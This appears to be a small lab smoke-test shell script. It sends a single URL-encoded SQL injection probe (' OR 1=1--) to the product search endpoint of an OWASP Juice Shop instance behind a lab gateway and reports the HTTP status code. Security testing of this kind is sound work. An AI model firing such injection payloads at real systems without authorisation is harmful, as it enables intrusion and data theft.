#!/bin/sh
# F1 smoke attack: a single classic SQL injection probe against juice-shop through the gateway.
# Target is fixed to the lab gateway (lab_edge); nothing else is reachable from this container.
set -eu
TARGET="${TARGET:-http://gateway:8081}"
curl -s -o /dev/null -w '%{http_code}\n' -A "vigia-attacker/smoke" \
  "${TARGET}/rest/products/search?q=%27%20OR%201%3D1--"
